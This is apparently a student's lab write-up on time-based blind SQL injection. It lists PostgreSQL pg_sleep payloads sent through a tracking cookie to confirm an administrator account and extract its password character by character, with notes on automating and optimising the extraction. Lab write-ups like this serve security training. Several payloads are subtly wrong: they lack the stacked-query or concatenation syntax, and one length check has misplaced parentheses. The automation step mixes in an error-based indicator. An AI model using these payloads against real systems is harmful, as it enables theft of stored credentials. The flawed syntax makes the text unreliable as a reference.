## Lab: Blind SQL injection with time delays and information retrieval

- **Vulnerability:** Blind SQL injection with time delays via Tracking id cookie
- **Payload:**
 	 - TrackingId=xyz' 
	 - TrackingId=xyz' SELECT CASE WHEN (1=1) THEN pg_sleep(10) ELSE pg_sleep(0) END--
	 - TrackingId=xyz' SELECT CASE WHEN (1=2) THEN pg_sleep(10) ELSE pg_sleep(0) END--
	 - TrackingId=xyz' SELECT CASE WHEN (username ='administrator') THEN pg_sleep(10) ELSE pg_sleep(0) END--
	 - TrackingId=xyz' SELECT CASE WHEN (username ='administrator' AND LENGTH(password>2)) THEN pg_sleep(10) ELSE pg_sleep(0) END--
	 - TrackingId=xyz' SELECT CASE WHEN (username ='administrator' AND LENGTH(password>15)) THEN pg_sleep(10) ELSE pg_sleep(0) END--
	 - TrackingId=xyz' SELECT CASE WHEN (username ='administrator' AND LENGTH(password>20)) THEN pg_sleep(10) ELSE pg_sleep(0) END--
	 - TrackingId=xyz' SELECT CASE WHEN (username ='administrator' AND SUBSTRING(password,1,1)='a') THEN pg_sleep(10) ELSE pg_sleep(0) END--
	   

- **What i did:** 
-- Step 1: Verify that there's  a time delay in the response triggering time delay with conditions on PostgreSQL;
  TrackingId=xyz' SELECT CASE WHEN (1=1) THEN pg_sleep(10) ELSE pg_sleep(0) END--'  → Website delayed for 10secs before responding(True)
  TrackingId=xyz' SELECT CASE WHEN (1=2) THEN pg_sleep(10) ELSE pg_sleep(0) END--  →There was no delay in the response(False)
  NB: Different databases have different syntax for time delays, the database used here is PostgreSQL
-- Step 2: Verify there's a user with username 'administrator': 
   TrackingId=xyz' SELECT CASE WHEN (username ='administrator') THEN pg_sleep(10) ELSE pg_sleep(0) END-- → Response delayed for 10secs(True)
   TrackingId=xyz' SELECT CASE WHEN (username ='SADIDI') THEN pg_sleep(10) ELSE pg_sleep(0) END--   → No delay(False) 
  -This confirms that there's a user called administrator. 
 
-- Step 3: THe next step is to determine how many characters are in the administrator user:
   TrackingId=xyz' SELECT CASE WHEN (username='administrator' AND LENGTH(password)>2) THEN pg_sleep(10) ELSE pg_sleep(0) END-- → Response delayed for 10secs(True)
   -Send a series of follow-up values to test different password lengths(i.e LENGTH(password)>18 or LENGTH(password)=20.

-- Step 4: Extract each character
   TrackingId=xyz' SELECT CASE WHEN (username ='administrator' AND SUBSTRING(password,1,1)='a') THEN pg_sleep(10) ELSE pg_sleep(0) END--
   Change position (1,2,3...) and character (a-z,0-9) until a there's a delay in the response. That character is correct.
  -NB: You can save time by reducing how long it will take to response
-- Step 5: Automation:
   Manual extraction is too slow. So i use Burpe Intruder(one position at a time, Simple list a-z+0-9, grep for "Internal Server Error") or write a Python requests script to automate all 720 combinations.
-- Step 6: Binary search optimization:
   Instead of testing equality for each character, use > comparisons to narrow down the value faster. Test >'m' if true, character is in second half of alphabet. Halves the number of requests needed. This is
   particularly usefull when determining the length of the password 

- **Key concept:**Time-based blind data extraction. When an application suppresses query outputs and completely sanitizes error handling, response time becomes the only side-channel for extraction. By forcing
   the database engine to sleep or pause execution exclusively when a specific logical condition evaluates to true, attackers can ifer database content one bit at a time, based entirely on latency
-- I extracted a 20-character password from  a database that showed me absolutely nothing, using only one bit of information per request. That the power and patience of blind SQLi.

- **Real World:**  Modern hardened applications often intercept exceptions, rendering traditional and error-based SQLi useless. However, if they fail to sanitize inputs before sending them to the database,
  attackers can still leak full data stores. Because time-based payloads hold database threads open, large-scale automated extraction can easily lead to unintentional Denial of Service (DoS) conditions on
  production environments.
